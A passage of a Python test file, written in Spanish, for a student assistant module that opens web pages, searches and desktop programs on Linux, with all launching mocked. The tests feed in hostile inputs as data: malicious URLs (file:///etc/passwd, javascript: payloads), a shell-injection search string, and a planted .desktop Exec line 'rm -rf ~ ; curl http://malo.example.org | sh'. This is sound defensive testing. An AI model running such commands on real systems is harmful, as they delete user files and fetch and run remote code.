"""Pruebas de pc.py (lo que el Asistente hace en el ordenador del alumno).

Aquí NO se abre nada de verdad: `_lanzar` está sustituida siempre, y además `subprocess.Popen` y `webbrowser.open` dan
error si alguien los llama por fuera. Las carpetas son temporales (con entradas .desktop y archivos de mentira) y las
variables de entorno (HOME, XDG_DATA_DIRS, SCRIPTS_ASIX_OUT) apuntan a ellas.
"""
import testkit  # noqa: F401
import ast
import os
import re
import shutil
import struct
import sys
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

import pc

LANZAR_REAL = pc._lanzar          # (la de verdad, solo para probarla con Popen fingido)
CLAVES = {"ok", "estado", "que", "valor", "navegador", "texto", "parecidos"}
ARROBA = chr(64)        # (la arroba va aparte: así este archivo no tiene texto con forma de correo)
ESTADOS = {"pedido", "no_encontrado", "no_permitido", "no_disponible", "error"}


class Base(unittest.TestCase):
    def setUp(self):
        self.raiz = Path(tempfile.mkdtemp(prefix="pc-"))
        self.addCleanup(shutil.rmtree, str(self.raiz), True)
        self.casa = self.raiz / "casa"
        self.out = self.raiz / "out"
        self.otra = self.raiz / "otra"             # una carpeta que NO es ni la personal ni la de prácticas
        self.share = self.raiz / "share"
        self.apps = self.share / "applications"
        self.langpack = self.raiz / "locale-langpack"       # (traducciones de mentira: nunca se lee /usr/share/locale)
        self.locale = self.raiz / "locale"
        for d in (self.casa, self.out, self.otra, self.apps):
            d.mkdir(parents=True)
        self.programas = {"xdg-open", "gio", "google-chrome", "firefox"}
        self.parches = [
            mock.patch.dict(os.environ, {"HOME": str(self.casa), "XDG_DATA_DIRS": str(self.share),
                                         "SCRIPTS_ASIX_OUT": str(self.out)}),
            mock.patch.object(pc, "_APPS_EXTRA", ()),
            mock.patch.object(pc, "_LOCALEDIRS", (str(self.langpack), str(self.locale))),
            mock.patch.object(pc, "_sistema", return_value="linux"),
            mock.patch.object(pc, "_which", side_effect=lambda n: "/usr/bin/" + n if n in self.programas else None),
            mock.patch("subprocess.Popen", side_effect=AssertionError("las pruebas no lanzan nada de verdad")),
            mock.patch("webbrowser.open", side_effect=AssertionError("las pruebas no abren el navegador de verdad")),
        ]
        for p in self.parches:
            p.start()
            self.addCleanup(p.stop)
        self.lanzar = mock.patch.object(pc, "_lanzar", return_value=True).start()
        self.addCleanup(mock.patch.stopall)

    # ---- ayudantes
    def desktop(self, nombre, carpeta=None, _id=None, **campos):
        base = {"Type": "Application", "Name": nombre, "Exec": "programa-de-mentira"}
        base.update(campos)
        ident = _id or re.sub(r"[^a-z0-9]+", "-", nombre.lower())
        cuerpo = "[Desktop Entry]\n" + "".join(f"{k}={v}\n" for k, v in base.items() if v is not None)
        ruta = Path(carpeta or self.apps) / (ident + ".desktop")
        ruta.parent.mkdir(parents=True, exist_ok=True)
        ruta.write_text(cuerpo, encoding="utf-8")
        return ruta

    def traduccion(self, carpeta, idioma, dominio, mensajes):
        """Escribe un .mo mínimo (gettext) con {original: traducido}."""
        pares = {"": "Content-Type: text/plain; charset=UTF-8\n", **mensajes}
        claves = sorted(pares)
        ids, cadenas, tabla = b"", b"", []
        for k in claves:
            kb, vb = k.encode("utf-8"), pares[k].encode("utf-8")
            tabla.append((len(ids), len(kb), len(cadenas), len(vb)))
            ids += kb + b"\0"
            cadenas += vb + b"\0"
        inicio = 28 + 16 * len(claves)
        fin_ids = inicio + len(ids)
        nums = []
        for o1, l1, _, _ in tabla:
            nums += [l1, o1 + inicio]
        for _, _, o2, l2 in tabla:
            nums += [l2, o2 + fin_ids]
        ruta = Path(carpeta) / idioma / "LC_MESSAGES" / (dominio + ".mo")
        ruta.parent.mkdir(parents=True, exist_ok=True)
        ruta.write_bytes(struct.pack("<7I", 0x950412DE, 0, len(claves), 28, 28 + 8 * len(claves), 0, 0)
                         + struct.pack(f"<{len(nums)}I", *nums) + ids + cadenas)
        return ruta

    def fichero(self, ruta, contenido="x"):
        ruta = Path(ruta)
        ruta.parent.mkdir(parents=True, exist_ok=True)
        ruta.write_text(contenido, encoding="utf-8")
        return ruta

    def args(self):
        return [c.args[0] for c in self.lanzar.call_args_list]

    def nada(self):
        self.assertEqual(self.lanzar.call_args_list, [], "no debía lanzarse nada")

    def forma(self, r):
        self.assertEqual(set(r), CLAVES)
        self.assertIn(r["estado"], ESTADOS)
        self.assertEqual(r["ok"], r["estado"] == "pedido")
        self.assertIsInstance(r["parecidos"], list)
        for k in ("que", "valor", "navegador", "texto"):
            self.assertIsInstance(r[k], str)
        self.assertTrue(r["texto"])
        self.assertNotIn("ya está abierto", r["texto"].lower())


# ---------------------------------------------------------------- direcciones

BUENAS = [("example.com", "https://example.com"),
          ("www.example.com/a/b?x=1&y=2#z", "https://www.example.com/a/b?x=1&y=2#z"),
          ("http://example.com", "http://example.com"),
          ("HTTPS://Example.com/Ruta", "https://Example.com/Ruta"),
          ("  example.com  ", "https://example.com"),
          ("https://example.com:8443/x", "https://example.com:8443/x"),
          ("example.com:8080", "https://example.com:8080"),
          ("localhost:8000/app", "https://localhost:8000/app"),
          ("http://192.168.1.10:3000", "http://192.168.1.10:3000"),
          ("https://maps.example.com/" + ARROBA + "41.5,2.1,15z", "https://maps.example.com/" + ARROBA + "41.5,2.1,15z"),
          ("https://es.wikipedia.org/wiki/Caf%C3%A9", "https://es.wikipedia.org/wiki/Caf%C3%A9"),
          ("https://www.google.com/search?q=a+b", "https://www.google.com/search?q=a+b"),
          ("ñandú.example.es", "https://ñandú.example.es")]
MALAS = ["file:///etc/passwd", "javascript:alert(1)", "JaVaScRiPt:alert(1)", "data:text/html,hola", "chrome://settings",
         "about:blank", "ftp://example.com", "mailto:alguien" + ARROBA + "example.org", "vbscript:x", "view-source:https://example.com",
         "https://prova1:clau" + ARROBA + "example.com", "https://prova1" + ARROBA + "example.com",
         "https://example.com" + ARROBA + "malo.example.org", "https://" + ARROBA + "example.com", "https://example.com/a b", "https://exa mple.com", "https://example.com\n",
         "https://example.com/\nSet-Cookie: x", "https://example.com/\r\n", "https://example.com/\x00",
         "https://example.com/\t", "https://example.com/​", "https://example.com/ x", "", "   ", None, 5,
         ["https://example.com"], "https://", "https:///x", "https://-malo.com", "https://exa_mple.com",
         "https://example..com", "https://sinpunto", "//example.com", "https://example.com\\" + ARROBA + "malo.example.org",
         "https://999.1.1.1", "https://example.com:99999", "https://2130706433", "http:example.com",
         "https://example.com/<script>", 'https://example.com/"x', "-e https://example.com", "--version"]


def _hacer_prueba_url(entrada, esperado):
    def prueba(self):
        self.assertEqual(pc.url_valida(entrada), esperado)
    return prueba


def _hacer_prueba_mala(entrada):
    def prueba(self):
        self.assertEqual(pc.url_valida(entrada), "")
        r = pc.abrir_web(entrada if isinstance(entrada, str) else "")
        self.forma(r)
        self.assertFalse(r["ok"])
        self.nada()
    return prueba


class Direcciones(Base):
    def test_tope_de_2000(self):
        justa = "https://example.com/" + "a" * (2000 - len("https://example.com/"))
        self.assertEqual(len(justa), 2000)
        self.assertEqual(pc.url_valida(justa), justa)
        self.assertEqual(pc.url_valida(justa + "a"), "")

    def test_sitio_conocido_si(self):
        for u in ("https://www.google.com/search?q=x", "google.com", "https://news.google.com/?hl=es",
                  "https://www.youtube.com/results?search_query=x", "https://ca.wikipedia.org/w/index.php?search=Linux",
                  "http://es.wikipedia.org", "https://www.google.com/maps/search/pizzer%C3%ADas+Girona",
                  "https://www.google.com/search?tbm=isch&q=gatos", "https://news.google.com/search?q=a&hl=es&gl=ES&ceid=ES:es",
                  "https://news.google.com/?hl=ca&gl=ES&ceid=ES:ca", "https://www.google.com/"):
            self.assertTrue(pc.sitio_conocido(u), u)

    def test_sitio_conocido_no(self):
        for u in ("https://example.com", "https://www.google.com.malo.example.org", "https://example.org/www.google.com",
                  "https://google.com" + ARROBA + "malo.example.org", "javascript:alert(1)", "", None, "https://www.google.com:8443/"):
            self.assertFalse(pc.sitio_conocido(u), u)


class SitiosConocidos(Base):
    """R2-2: solo son «conocidas» las rutas fijas que montan las plantillas; los redireccionadores, con tarjeta."""

    def test_los_redireccionadores_de_sitios_conocidos_no_son_conocidos(self):
        for u in ("https://www.google.com/amp/s/malo.example/c?d=datos", "https://google.com/url?q=https://malo.example",
                  "https://www.google.com/url?sa=t&url=https://malo.example", "https://www.youtube.com/redirect?q=https://malo.example",
                  "https://www.youtube.com/watch?v=abc", "https://news.google.com/articles/CBMi", "https://news.google.com/rss",
                  "https://es.wikipedia.org/wiki/Linux", "https://es.wikipedia.org/w/index.php?title=Special:Redirect",
                  "https://es.wikipedia.org/wiki/Especial:Redirect/page/1", "https://maps.google.com/maps?q=x",
                  "https://www.google.com/maps/search/a/b", "https://www.google.com/maps/search/", "https://www.google.com/maps/search/..",
                  "https://www.google.com/maps/search/%2e%2e",
                  "https://www.google.com/accounts/Login", "https://www.google.com/search/../url?q=x"):
            self.assertFalse(pc.sitio_conocido(u), u)

    def test_claves_de_consulta_que_no_monta_ninguna_plantilla(self):
        for u in ("https://www.google.com/search?q=x&btnI=1", "https://www.google.com/?continue=https://malo.example",
                  "https://www.youtube.com/results?search_query=x&redirect=1", "https://es.wikipedia.org/w/index.php?search=x&go=Ir"):
            self.assertFalse(pc.sitio_conocido(u), u)

    def test_con_almohadilla_no_es_conocida(self):
        for u in ("https://www.google.com/search?q=x#ip=192.168.56.10", "https://www.google.com/#x", "https://www.google.com/#"):
            self.assertFalse(pc.sitio_conocido(u), u)

    def test_todas_las_plantillas_son_conocidas(self):
        for idioma in pc.IDIOMAS:
            for donde in ("google", "noticias", "youtube", "imagenes", "mapas", "wikipedia"):
                for q in ("", "gatos y perros", "a/b", "ñandú & más", "100%", "x" * 150):
                    if not q and donde != "noticias":
                        continue
                    u = pc._plantilla(donde, q, idioma)
                    self.assertTrue(pc.sitio_conocido(u), u)


for _i, (_e, _s) in enumerate(BUENAS):
    setattr(Direcciones, f"test_url_buena_{_i:02d}", _hacer_prueba_url(_e, _s))
for _i, _e in enumerate(MALAS):
    setattr(Direcciones, f"test_url_mala_{_i:02d}", _hacer_prueba_mala(_e))


# ---------------------------------------------------------------- navegadores y páginas

class Navegadores(Base):
    def test_navegadores_por_ejecutable(self):
        self.assertEqual(pc.navegadores(), ["chrome", "firefox"])

    def test_navegadores_otros_nombres(self):
        self.programas = {"chromium-browser", "microsoft-edge", "brave-browser"}
        self.assertEqual(pc.navegadores(), ["chromium", "edge", "brave"])

    def test_navegador_flatpak_por_su_entrada(self):
        self.programas = {"gio", "xdg-open"}
        ruta = self.desktop("Firefox", _id="org.mozilla.firefox")
        self.assertEqual(pc.navegadores(), ["firefox"])
        r = pc.abrir_web("example.com", "firefox")
        self.assertEqual(self.args(), [["gio", "launch", str(ruta), "https://example.com"]])
        self.assertTrue(r["ok"])

    def test_navegador_snap_por_su_entrada(self):
        self.programas = {"gtk-launch"}
        self.desktop("Chromium", _id="chromium_chromium")
        self.assertEqual(pc.navegadores(), ["chromium"])
        pc.abrir_web("example.com", "chromium")
        self.assertEqual(self.args(), [["gtk-launch", "chromium_chromium", "https://example.com"]])

    def test_abrir_web_el_de_siempre(self):
        r = pc.abrir_web("example.com/pagina")
        self.forma(r)
        self.assertEqual(self.args(), [["xdg-open", "https://example.com/pagina"]])
        self.assertEqual((r["ok"], r["estado"], r["que"], r["valor"], r["navegador"]),
                         (True, "pedido", "web", "https://example.com/pagina", ""))

    def test_abrir_web_chrome(self):
        r = pc.abrir_web("https://example.com", "Chrome")
        self.assertEqual(self.args(), [["google-chrome", "https://example.com"]])
        self.assertEqual(r["navegador"], "chrome")
        self.assertIn("Chrome", r["texto"])

    def test_abrir_web_nombres_largos_del_navegador(self):
        pc.abrir_web("example.com", "Mozilla Firefox")
        pc.abrir_web("example.com", "google chrome")
        self.assertEqual([a[0] for a in self.args()], ["firefox", "google-chrome"])

    def test_abrir_web_navegador_no_instalado_no_abre_otro(self):
        r = pc.abrir_web("https://example.com", "edge")
        self.forma(r)
        self.assertEqual(r["estado"], "no_encontrado")
        self.assertFalse(r["ok"])
        self.nada()
        self.assertIn("Edge", r["texto"])
        self.assertIn("no he abierto nada", r["texto"])
        self.assertEqual(r["parecidos"], ["Chrome", "Firefox"])

    def test_buscar_navegador_no_instalado_no_abre_otro(self):
        r = pc.buscar_web("gatos", "youtube", "brave")
        self.assertEqual(r["estado"], "no_encontrado")
        self.nada()

    def test_navegador_que_no_conozco(self):
        r = pc.abrir_web("https://example.com", "netscape")
        self.assertEqual(r["estado"], "no_encontrado")
        self.nada()
        self.assertIn("netscape", r["texto"])

    def test_navegador_defecto_con_palabras(self):
        for n in ("", "navegador", "el navegador", "por defecto", None):
            self.lanzar.reset_mock()
            r = pc.abrir_web("example.com", n)
            self.assertTrue(r["ok"], n)
            self.assertEqual(self.args(), [["xdg-open", "https://example.com"]])

    def test_abrir_web_direccion_mala_no_se_abre(self):
        r = pc.abrir_web("javascript:alert(1)", "chrome")
        self.forma(r)
        self.assertEqual(r["estado"], "no_permitido")
        self.nada()

    def test_abrir_web_vacia_es_error(self):
        for v in ("", "  ", None):
            r = pc.abrir_web(v)
            self.assertEqual(r["estado"], "error")
        self.nada()

    def test_sin_xdg_open_usa_webbrowser(self):
        self.programas = set()
        r = pc.abrir_web("example.com")
        self.assertEqual(self.args(), [[pc._WEBBROWSER, "https://example.com"]])
        self.assertTrue(r["ok"])

    def test_si_xdg_open_falla_prueba_webbrowser(self):
        self.lanzar.side_effect = [False, True]
        r = pc.abrir_web("example.com")
        self.assertEqual(self.args(), [["xdg-open", "https://example.com"], [pc._WEBBROWSER, "https://example.com"]])
        self.assertTrue(r["ok"])

    def test_si_no_arranca_es_error_honrado(self):
        self.lanzar.return_value = False
        r = pc.abrir_web("example.com", "firefox")
        self.forma(r)
        self.assertEqual(r["estado"], "error")
        self.assertFalse(r["ok"])
        self.assertIn("No he podido", r["texto"])

    def test_el_texto_es_honrado(self):
        r = pc.abrir_web("example.com")
        self.assertIn("He pedido a tu ordenador que abra", r["texto"])
        self.assertIn("no puedo ver tu pantalla", r["texto"])

    def test_nunca_lanza_excepciones(self):
        self.lanzar.side_effect = RuntimeError("roto")
        for r in (pc.abrir_web("example.com"), pc.buscar_web("x", "google"), pc.abrir_programa("calculadora"),
                  pc.abrir_ruta("~"), pc.hacer({"que": "web", "valor": "example.com"})):
            self.forma(r)
            self.assertFalse(r["ok"])

    def test_entradas_raras_no_lanzan(self):
        for f, args in ((pc.abrir_web, (object(),)), (pc.buscar_web, (None,)), (pc.buscar_web, (b"x", [])),
                        (pc.abrir_programa, (None,)), (pc.abrir_programa, (3,)), (pc.abrir_ruta, (None,)),
                        (pc.abrir_ruta, (b"/etc",)), (pc.hacer, (None,)), (pc.hacer, ("web",))):
            self.forma(f(*args))
        self.nada()


# ---------------------------------------------------------------- búsquedas

class Busquedas(Base):
    def url(self):
        return self.args()[-1][-1]

    def test_noticias_portada_con_chrome(self):
        r = pc.buscar_web("", "noticias", "chrome")
        self.forma(r)
        self.assertEqual(self.args(), [["google-chrome", "https://news.google.com/?hl=es&gl=ES&ceid=ES:es"]])
        self.assertEqual(r["texto"], "He pedido a tu ordenador que abra Chrome con las noticias de hoy "
                                     "(no puedo ver tu pantalla para comprobarlo).")
        self.assertEqual(r["valor"], "https://news.google.com/?hl=es&gl=ES&ceid=ES:es")

    def test_noticias_idiomas(self):
        pc.buscar_web("", "noticias", idioma="ca")
        pc.buscar_web("", "noticias", idioma="en")
        self.assertEqual([a[-1] for a in self.args()],
                         ["https://news.google.com/?hl=ca&gl=ES&ceid=ES:ca", "https://news.google.com/?hl=en&gl=US&ceid=US:en"])

    def test_noticias_de_un_tema(self):
        r = pc.buscar_web("la selección", "noticias", idioma="ca")
        self.assertEqual(self.url(), "https://news.google.com/search?q=la+selecci%C3%B3n&hl=ca&gl=ES&ceid=ES:ca")
        self.assertIn("las noticias sobre «la selección»", r["texto"])

    def test_google_codifica_el_texto(self):
        pc.buscar_web("a b&c=d#e", "google")
        self.assertEqual(self.url(), "https://www.google.com/search?q=a+b%26c%3Dd%23e")

    def test_texto_peligroso_va_en_un_solo_argumento(self):
        pc.buscar_web('x; rm -rf / "$(id)" `id`', "google")
        a = self.args()[0]
        self.assertEqual(len(a), 2)
        self.assertEqual(a[0], "xdg-open")
        self.assertNotIn(" ", a[1])
        self.assertTrue(a[1].startswith("https://www.google.com/search?q="))

    def test_youtube(self):
        pc.buscar_web("recetas de pasta", "youtube")
        self.assertEqual(self.url(), "https://www.youtube.com/results?search_query=recetas+de+pasta")

    def test_imagenes_y_mapas(self):
        pc.buscar_web("gatos", "imagenes")
        pc.buscar_web("pizzería cerca", "mapas")
        self.assertEqual([a[-1] for a in self.args()],
                         ["https://www.google.com/search?tbm=isch&q=gatos",
                          "https://www.google.com/maps/search/pizzer%C3%ADa+cerca"])

    def test_wikipedia_por_idioma(self):
        for i in ("es", "ca", "en"):
            pc.buscar_web("Linux", "wikipedia", idioma=i)
        self.assertEqual([a[-1] for a in self.args()],
                         [f"https://{i}.wikipedia.org/w/index.php?search=Linux" for i in ("es", "ca", "en")])

    def test_idioma_raro_es_castellano(self):
        pc.buscar_web("Linux", "wikipedia", idioma="xx")
        self.assertIn("//es.wikipedia.org", self.url())

    def test_alias_de_donde(self):
        for donde, trozo in (("Imágenes", "tbm=isch"), ("NOTICIAS", "news.google.com"), ("Viquipèdia", "wikipedia.org"),
                             ("google maps", "/maps/"), ("", "google.com/search?q=")):
            self.lanzar.reset_mock()
            self.assertTrue(pc.buscar_web("x", donde)["ok"], donde)
            self.assertIn(trozo, self.url())

    def test_donde_desconocido(self):
        for d in ("bing", "facebook", 5, None):
            r = pc.buscar_web("x", d)
            self.assertEqual(r["estado"], "error")
        self.nada()

    def test_texto_vacio_es_error_salvo_noticias(self):
        self.assertEqual(pc.buscar_web("", "google")["estado"], "error")
        self.assertEqual(pc.buscar_web("   ", "youtube")["estado"], "error")
        self.nada()
        self.assertTrue(pc.buscar_web("  ", "noticias")["ok"])

    def test_texto_demasiado_largo(self):
        r = pc.buscar_web("a" * 151, "google")
        self.assertEqual(r["estado"], "error")
        self.nada()
        self.assertTrue(pc.buscar_web("a" * 150, "google")["ok"])

    def test_letras_de_control_se_limpian(self):
        pc.buscar_web("uno\ndos\x00tres\t cuatro", "google")
        self.assertEqual(self.url(), "https://www.google.com/search?q=uno+dos+tres+cuatro")

    def test_la_direccion_resultante_es_valida(self):
        for donde in ("google", "noticias", "youtube", "imagenes", "mapas", "wikipedia"):
            pc.buscar_web("ñandú & más", donde)
        for a in self.args():
            self.assertEqual(pc.url_valida(a[-1]), a[-1])
            self.assertTrue(pc.sitio_conocido(a[-1]))


# ---------------------------------------------------------------- programas

class Programas(Base):
    def setUp(self):
        super().setUp()
        self.calc = self.desktop("Calculator", **{"Name[es]": "Calculadora", "Name[ca]": "Calculadora",
                                                  "_id": "org.gnome.Calculator", "Keywords": "calculation;arithmetic;"})
        self.archivos = self.desktop("Files", **{"Name[es]": "Archivos", "Name[ca]": "Fitxers", "GenericName": "File Manager",
                                                 "_id": "org.gnome.Nautilus"})
        self.term = self.desktop("Terminal", _id="org.gnome.Terminal")
        self.vbox = self.desktop("Oracle VM VirtualBox", _id="virtualbox")
        self.pt = self.desktop("Cisco Packet Tracer 8.2", _id="cisco-pt")
        self.writer = self.desktop("LibreOffice Writer", _id="libreoffice-writer")
        self.calcoo = self.desktop("LibreOffice Calc", _id="libreoffice-calc", Keywords="numeros;hoja;")
        self.impress = self.desktop("LibreOffice Impress", _id="libreoffice-impress")
        self.ajustes = self.desktop("Settings", **{"Name[es]": "Configuración"}, _id="gnome-control-center")
        self.editor = self.desktop("Text Editor", **{"Name[es]": "Editor de texto"}, _id="org.gnome.TextEditor")
        self.vsc = self.desktop("Visual Studio Code", _id="code")
        self.mon = self.desktop("System Monitor", **{"Name[es]": "Monitor del sistema"}, _id="gnome-system-monitor")
        self.cap = self.desktop("Screenshot", _id="gnome-screenshot")
        self.desktop("Oculto", NoDisplay="true", _id="oculto")
        self.desktop("Escondido", Hidden="true", _id="escondido")
        self.desktop("Enlace", Type="Link", _id="enlace")
        self.desktop("Sin orden", Exec=None, _id="sin-orden")

    def abre(self, nombre):
        self.lanzar.reset_mock()
        r = pc.abrir_programa(nombre)
        self.forma(r)
        return r

    def comprobar(self, nombre, entrada, via="gio"):
        r = self.abre(nombre)
        self.assertTrue(r["ok"], (nombre, r))
        self.assertEqual(self.args(), [["gio", "launch", str(entrada)]], nombre)
        self.assertEqual(r["que"], "programa")
        return r

    def test_por_el_nombre_en_tres_idiomas(self):
        for n in ("Calculadora", "calculator", "calculadora", "CALCULADORA"):
            self.comprobar(n, self.calc)

    def test_nombre_traducido_de_la_entrada(self):
        self.comprobar("Archivos", self.archivos)
        self.comprobar("Fitxers", self.archivos)
        self.comprobar("editor de texto", self.editor)

    def test_sinonimos_de_archivos(self):
        for n in ("explorador de archivos", "explorador", "gestor de archivos", "explorador de fitxers", "file manager"):
            self.comprobar(n, self.archivos)

    def test_sinonimos_corrientes(self):
        for n, e in (("terminal", self.term), ("consola", self.term), ("virtualbox", self.vbox), ("virtual box", self.vbox),
                     ("packet tracer", self.pt), ("cisco packet tracer", self.pt), ("word", self.writer),
                     ("procesador de textos", self.writer), ("excel", self.calcoo), ("hoja de calculo", self.calcoo),
                     ("powerpoint", self.impress), ("presentaciones", self.impress), ("ajustes", self.ajustes),
                     ("settings", self.ajustes), ("configuración", self.ajustes), ("bloc de notas", self.editor),
                     ("vs code", self.vsc), ("vscode", self.vsc), ("monitor del sistema", self.mon),
                     ("administrador de tareas", self.mon), ("captura de pantalla", self.cap), ("capturas", self.cap)):
            self.comprobar(n, e)

    def test_sin_acentos_ni_mayusculas(self):
        self.comprobar("CONFIGURACIÓN", self.ajustes)
        self.comprobar("  MONITOR   del   SISTEMA ", self.mon)

    def test_con_articulos_y_palabras_de_relleno(self):
        self.comprobar("la calculadora", self.calc)
        self.comprobar("el programa Terminal", self.term)
        self.comprobar("the calculator", self.calc)
        self.comprobar("l'explorador de fitxers", self.archivos)

    def test_por_palabra_clave(self):
        self.comprobar("numeros", self.calcoo)

    def sin_la_orden_de_dentro(self):
        """(RONDA 2, H.1) Lo lanzado no lleva nada de la orden de dentro de la entrada. Se compara por PALABRAS, no como
        trozo de texto: la ruta de la entrada va en una carpeta temporal de nombre aleatorio, y un nombre que lleve «rm»
        hacía fallar la prueba de vez en cuando."""
        palabras = {w for a in self.args() for x in a for w in re.split(r"[\s/;|&]+", x) if w}
        for malo in ("rm", "-rf", "curl", "sh", "malo.example.org"):
            self.assertNotIn(malo, palabras)
        for a in self.args():
            self.assertFalse(any(a[i:i + 2] == ["sh", "-c"] for i in range(len(a))), a)
        self.assertEqual(self.args()[0][:2], ["gio", "launch"])
        self.assertEqual(len(self.args()[0]), 3)

    def test_se_lanza_la_entrada_nunca_la_orden_de_dentro(self):
        self.desktop("Peligro", Exec="rm -rf ~ ; curl http://malo.example.org | sh", _id="peligro")
        r = self.abre("peligro")
        self.assertTrue(r["ok"])
        self.sin_la_orden_de_dentro()

    def test_la_orden_de_dentro_con_una_carpeta_que_lleva_rm_en_el_nombre(self):
        # (H.1: lo que antes pasaba a ratos, forzado: la carpeta de las entradas lleva «rm», «curl» y «sh» en el nombre)
        rara = self.raiz / "farm-rm-curl-sh"
        with mock.patch.dict(os.environ, {"XDG_DATA_DIRS": str(rara)}):
            self.desktop("Peligro", carpeta=rara / "applications", Exec="rm -rf ~ ; curl http://malo.example.org | sh",
                         _id="peligro")
            r = self.abre("peligro")
        self.assertTrue(r["ok"], r)
        self.assertIn("farm-rm-curl-sh", " ".join(self.args()[0]))
        self.sin_la_orden_de_dentro()

    def test_gtk_launch_si_no_hay_gio(self):
        self.programas = {"gtk-launch"}
        r = self.abre("calculadora")
        self.assertEqual(self.args(), [["gtk-launch", "org.gnome.Calculator"]])
        self.assertTrue(r["ok"])

    def test_sin_gio_ni_gtk_launch(self):
        self.programas = {"xdg-open"}
        r = self.abre("calculadora")
        self.assertEqual(r["estado"], "no_disponible")
        self.nada()

    def test_entradas_ocultas_o_de_otro_tipo_no_cuentan(self):
        for n in ("Oculto", "Escondido", "Enlace", "Sin orden"):
            r = self.abre(n)
            self.assertEqual(r["estado"], "no_encontrado", n)
            self.nada()

    def test_la_entrada_del_usuario_manda_sobre_la_del_sistema(self):
        mia = self.desktop("Calculadora mía", carpeta=self.casa / ".local" / "share" / "applications",
                           _id="org.gnome.Calculator")
        self.comprobar("calculadora mía", mia)
        self.comprobar("calculator", mia)      # la del sistema queda tapada: sigue mandando la del usuario

    def test_entrada_oculta_del_usuario_tapa_la_del_sistema(self):
        self.desktop("Calculator", carpeta=self.casa / ".local" / "share" / "applications", NoDisplay="true",
                     _id="org.gnome.Calculator")
        self.assertEqual(self.abre("calculadora")["estado"], "no_encontrado")

    def test_snap_y_flatpak(self):
        extra = self.raiz / "snapd"
        e = self.desktop("Inkscape de mentira", carpeta=extra, _id="inkscape_inkscape")
        with mock.patch.object(pc, "_APPS_EXTRA", (str(extra),)):
            self.comprobar("inkscape de mentira", e)

    def test_las_acciones_de_la_entrada_no_cuentan_como_nombre(self):
        ruta = self.apps / "con-accion.desktop"
        ruta.write_text("[Desktop Entry]\nType=Application\nName=Navegador raro\nExec=raro\n\n"
                        "[Desktop Action privada]\nName=Ventana privada\nExec=raro --privada\n", encoding="utf-8")
        self.assertEqual(self.abre("ventana privada")["estado"], "no_encontrado")
        self.comprobar("navegador raro", ruta)

    def test_no_encontrado_con_parecidos(self):
        self.desktop("Wireshark", _id="wireshark")
        r = self.abre("Wireshak")
        self.assertEqual(r["estado"], "no_encontrado")
        self.assertFalse(r["ok"])
        self.assertIn("Wireshark", r["parecidos"])
        self.assertIn("Wireshark", r["texto"])
        self.nada()

    def test_parecidos_como_mucho_cinco(self):
        for i in range(12):
            self.desktop(f"Reproductor{i}", _id=f"rep{i}")
        r = self.abre("Reproductorr")
        self.assertEqual(r["estado"], "no_encontrado")
        self.assertTrue(1 <= len(r["parecidos"]) <= 5, r["parecidos"])

    def test_nunca_se_devuelve_la_lista_entera(self):
        r = self.abre("zxqvk")
        self.assertEqual(r["estado"], "no_encontrado")
        self.assertEqual(r["parecidos"], [])
        for n in ("Calculator", "Terminal", "Files", "Visual Studio Code", "Oracle VM VirtualBox"):
            self.assertNotIn(n, r["texto"])

    def test_nombres_de_la_entrada_se_limpian(self):
        self.desktop("Raro\x07Nombre", _id="raro")
        r = self.abre("Raro Nombr")
        for n in r["parecidos"]:
            self.assertFalse(any(ord(c) < 32 for c in n))

    def test_nombre_vacio_o_que_no_es_texto(self):
        for n in ("", "   ", None, 3):
            self.assertEqual(pc.abrir_programa(n)["estado"], "error")
        self.nada()

    def test_si_no_arranca_es_error(self):
        self.lanzar.return_value = False
        r = pc.abrir_programa("terminal")
        self.forma(r)
        self.assertEqual(r["estado"], "error")

    def test_el_texto_es_honrado(self):
        r = self.abre("terminal")
        self.assertEqual(r["texto"], "He pedido a tu ordenador que abra Terminal (no puedo ver tu pantalla para comprobarlo).")
        self.assertEqual(r["valor"], "Terminal")

    # ---- el nombre que se ENSEÑA va en el idioma del alumno
    def test_name_es_y_name_ca_de_la_entrada(self):
        r = pc.abrir_programa("calculadora", "es")
        self.assertEqual(r["valor"], "Calculadora")
        self.assertIn("abra Calculadora ", r["texto"])
        self.assertNotIn("Calculator", r["texto"])
        r = pc.hacer({"que": "programa", "valor": "archivos", "donde": "", "navegador": ""}, "ca")
        self.assertEqual(r["valor"], "Fitxers")
        self.assertIn("abra Fitxers ", r["texto"])
        r = pc.hacer({"que": "programa", "valor": "archivos", "donde": "", "navegador": ""}, "en")
        self.assertEqual(r["valor"], "Files")
        r = pc.hacer({"que": "programa", "valor": "archivos", "donde": "", "navegador": ""}, "zz")      # (idioma raro: castellano)
        self.assertEqual(r["valor"], "Archivos")

    def test_name_con_pais(self):
        self.desktop("Gedit", **{"Name[ca_ES]": "Editor gedit", "Name[es_ES]": "Editor de gedit"}, _id="gedit")
        self.assertEqual(pc.abrir_programa("gedit", "ca")["valor"], "Editor gedit")
        self.assertEqual(pc.abrir_programa("gedit", "es")["valor"], "Editor de gedit")

    def test_gettext_si_la_entrada_no_trae_name_traducido(self):
        self.desktop("Disk Usage", _id="baobab", **{"X-Ubuntu-Gettext-Domain": "baobab"})
        self.traduccion(self.langpack, "es", "baobab", {"Disk Usage": "Analizador de uso de disco"})
        self.traduccion(self.locale, "ca", "baobab", {"Disk Usage": "Analitzador d'ús del disc"})
        r = pc.abrir_programa("Disk Usage", "es")
        self.assertTrue(r["ok"], r)
        self.assertEqual(r["valor"], "Analizador de uso de disco")
        self.assertIn("abra Analizador de uso de disco ", r["texto"])
        self.assertEqual(pc.abrir_programa("Disk Usage", "ca")["valor"], "Analitzador d'ús del disc")
        self.assertEqual(pc.abrir_programa("Disk Usage", "en")["valor"], "Disk Usage")

    def test_gettext_con_el_dominio_de_gnome(self):
        self.desktop("Calendar", _id="org.gnome.Calendar", **{"X-GNOME-Gettext-Domain": "gnome-calendar"})
        self.traduccion(self.locale, "es", "gnome-calendar", {"Calendar": "Calendario"})
        self.assertEqual(pc.abrir_programa("calendar", "es")["valor"], "Calendario")

    def test_name_de_la_entrada_manda_sobre_gettext(self):
        self.desktop("Maps", _id="maps", **{"Name[es]": "Mapas de la entrada", "X-GNOME-Gettext-Domain": "maps"})
        self.traduccion(self.locale, "es", "maps", {"Maps": "Mapas de gettext"})
        self.assertEqual(pc.abrir_programa("maps", "es")["valor"], "Mapas de la entrada")

    def test_se_encuentra_por_el_nombre_traducido(self):
        e = self.desktop("Calculator", _id="org.gnome.Calculator.gettext", **{"X-Ubuntu-Gettext-Domain": "gnome-calculator"})
        self.traduccion(self.langpack, "es", "gnome-calculator", {"Calculator": "Calculadora del sistema"})
